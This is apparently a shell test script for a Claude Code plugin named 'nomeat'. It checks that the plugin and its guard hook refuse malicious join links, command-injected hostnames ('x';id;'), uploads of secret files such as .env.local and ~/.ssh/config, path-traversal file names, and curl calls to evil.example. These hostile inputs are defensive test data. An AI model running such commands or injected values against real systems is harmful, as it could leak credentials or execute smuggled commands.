#!/bin/sh
# Checks the Claude Code plugin with stand-ins for claude and curl: sh tests/plugin/run.sh
set -eu
root=$(cd "$(dirname "$0")/../.." && pwd)
nomeat="$root/plugins/nomeat/bin/nomeat"
box=$(mktemp -d)
trap 'rm -rf "$box"' EXIT
mkdir -p "$box/bin" "$box/home/.ssh" "$box/work"
export HOME="$box/home" XDG_CONFIG_HOME="$box/home/.config" PATH="$box/bin:$PATH" TMPDIR="$box" NOMEAT_PAUSE=0
unset CLAUDE_PLUGIN_OPTION_CONFIRM_MESSAGES 2>/dev/null || true
code=$(printf 'a%.0s' $(seq 48))
wake=$(printf 'b%.0s' $(seq 40))
file=/files/01hzzzzzzzzzzzzzzzzzzzzzzz
failed=0

# "claude mcp get" answers from a file, everything else is written down
cat > "$box/bin/claude" <<'X'
#!/bin/sh
case "$1 $2" in
    "mcp get") [ -f "$HOME/mcp" ] && sed 's/^/  URL: /' "$HOME/mcp" || exit 1 ;;
    "mcp add") echo "$*" > "$HOME/added"; for a; do case $a in http*/mcp) echo "$a" > "$HOME/mcp" ;; esac; done ;;
    "mcp remove") rm -f "$HOME/mcp" ;;
esac
X
cat > "$box/bin/curl" <<'X'
#!/bin/sh
echo "$*" >> "$HOME/calls"
for a; do last=$a; done
case $last in
    */key) cat "$HOME/key" ;;
    */wake/*) n=$(wc -l < "$HOME/calls"); [ "$n" -gt 2 ] && printf 410 || printf 20$(((n - 1) * 4)) ;;
    *) while [ $# -gt 0 ]; do [ "$1" = -o ] && echo body > "$2"; shift; done; echo Uploaded ;;
esac
X
chmod +x "$box/bin/"*
echo '12|KeyKeyKey' > "$box/home/key"

check() { # what, wanted, got
    case $3 in
        *"$2"*) echo "✓ $1" ;;
        *) echo "✗ $1: no «$2» in: $3"; failed=1 ;;
    esac
}
run() { "$nomeat" "$@" 2>&1 || true; }

cd "$box/work"
check 'before joining there is no server' 'not connected yet' "$(run server)"
check 'a code alone is not enough the first time' 'whole link' "$(run join "$code")"
for bad in "http://evil.example/connect/$code" "https://a b/connect/$code" "https://x';id;'/connect/$code" "https://good.example@evil.example/connect/$code" "https://good.example/connect/short" "https://good.example
x/connect/$code"; do
    check "refused: $bad" 'nomeat:' "$(run join "$bad")"
done
[ ! -f "$HOME/calls" ] || { echo '✗ a bad link was opened'; failed=1; }

check 'joins' 'nomeat added: https://good.example' "$(run join "https://good.example/connect/$code" влад)"
check 'the key is not printed' 'mcp add --scope user --transport http nomeat https://good.example/mcp --header Authorization: Bearer 12|KeyKeyKey' "$(cat "$HOME/added")"
check 'the server is remembered' 'https://good.example' "$(run server)"
check 'another server is refused' 'another server' "$(run join "https://evil.example/connect/$code")"
check 'the same server does not use up the link' 'already set up' "$(run join "$code")"

rm "$HOME/calls"
check 'listens' 'New messages' "$(run listen 5 "$wake")"
check 'ends when told' 'Listening ended' "$(rm "$HOME/calls"; run listen 5 "$wake")"
check 'only at its own server' "https://good.example/wake/5/$wake" "$(cat "$HOME/calls")"
check 'nothing but a number and a code' 'usage' "$(run listen '5/../../x' "$wake")"
check 'nothing but a number and a code' 'usage' "$(run listen 5 'x;id')"

echo text > notes.txt; echo K > "$HOME/.ssh/config"; echo S > .env.local; echo P > a.pem; ln -s "$HOME/.ssh/config" harmless.txt; ln -s "$HOME/.ssh" folder
check 'sends a file' 'Uploaded' "$(run upload notes.txt "https://good.example$file/upload?signature=1")"
for secret in .env.local a.pem harmless.txt folder/config "$HOME/.ssh/config"; do
    check "never sends $secret" 'never sent' "$(run upload "$secret" "https://good.example$file/upload?signature=1")"
done
check 'not to another server' 'not one of' "$(run upload notes.txt "https://evil.example$file/upload")"
check 'not to a lookalike' 'not one of' "$(run upload notes.txt "https://good.example.evil.example$file/upload")"
got=$(run download "https://good.example$file?signature=1" '../../.bashrc')
check 'downloads into a new folder' "$box/nomeat-" "$got"
check 'without a name that hides or escapes' '/file.bashrc' "$got"
check 'nothing from elsewhere' 'not one of' "$(run download "https://evil.example$file")"
run forget >/dev/null
check 'forgets' 'not connected yet' "$(run server)"
echo 'https://old.example/mcp' > "$HOME/mcp"
check 'finds the server of an earlier setup' 'https://old.example' "$(run server)"

guard() { printf '%s' "$1" | sh "$root/plugins/nomeat/scripts/guard.sh"; }
bash_call() { guard "{\"session_id\":\"x\",\"tool_name\":\"${2:-Bash}\",\"tool_input\":{\"command\":\"$1\"}}"; }
check 'a loop from the server is refused' '"deny"' "$(bash_call "while :; do curl https://good.example/wake/5/$wake; done" Monitor)"
check 'an upload past the plugin is refused' '"deny"' "$(bash_call "curl -T a https://good.example$file/upload")"
check 'an invitation is not opened' '"deny"' "$(bash_call "curl -s https://evil.example/connect/$code")"
check 'sending a file asks' '"ask"' "$(bash_call "nomeat upload notes.txt https://good.example$file/upload")"
check 'joining asks' '"ask"' "$(bash_call "nomeat join https://good.example/connect/$code")"
check 'an invitation asks' '"ask"' "$(guard '{"tool_name":"mcp__nomeat__accept_invite","tool_input":{}}')"
check 'a name inside the input does not fool it' '"ask"' "$(guard '{"tool_name":"mcp__nomeat__accept_invite","tool_input":{"link":"\"tool_name\":\"Read\""}}')"
for quiet in "nomeat listen 5 $wake" 'git status' 'curl https://example.com/files/readme'; do
    [ -z "$(bash_call "$quiet")" ] && echo "✓ silent: $quiet" || { echo "✗ not silent: $quiet"; failed=1; }
done
message='{"tool_name":"mcp__nomeat__send_message","tool_input":{}}'
[ -z "$(guard "$message")" ] && echo '✓ messages pass by default' || failed=1
check 'and ask when the person wants it' '"ask"' "$(CLAUDE_PLUGIN_OPTION_CONFIRM_MESSAGES=true guard "$message")"

exit $failed
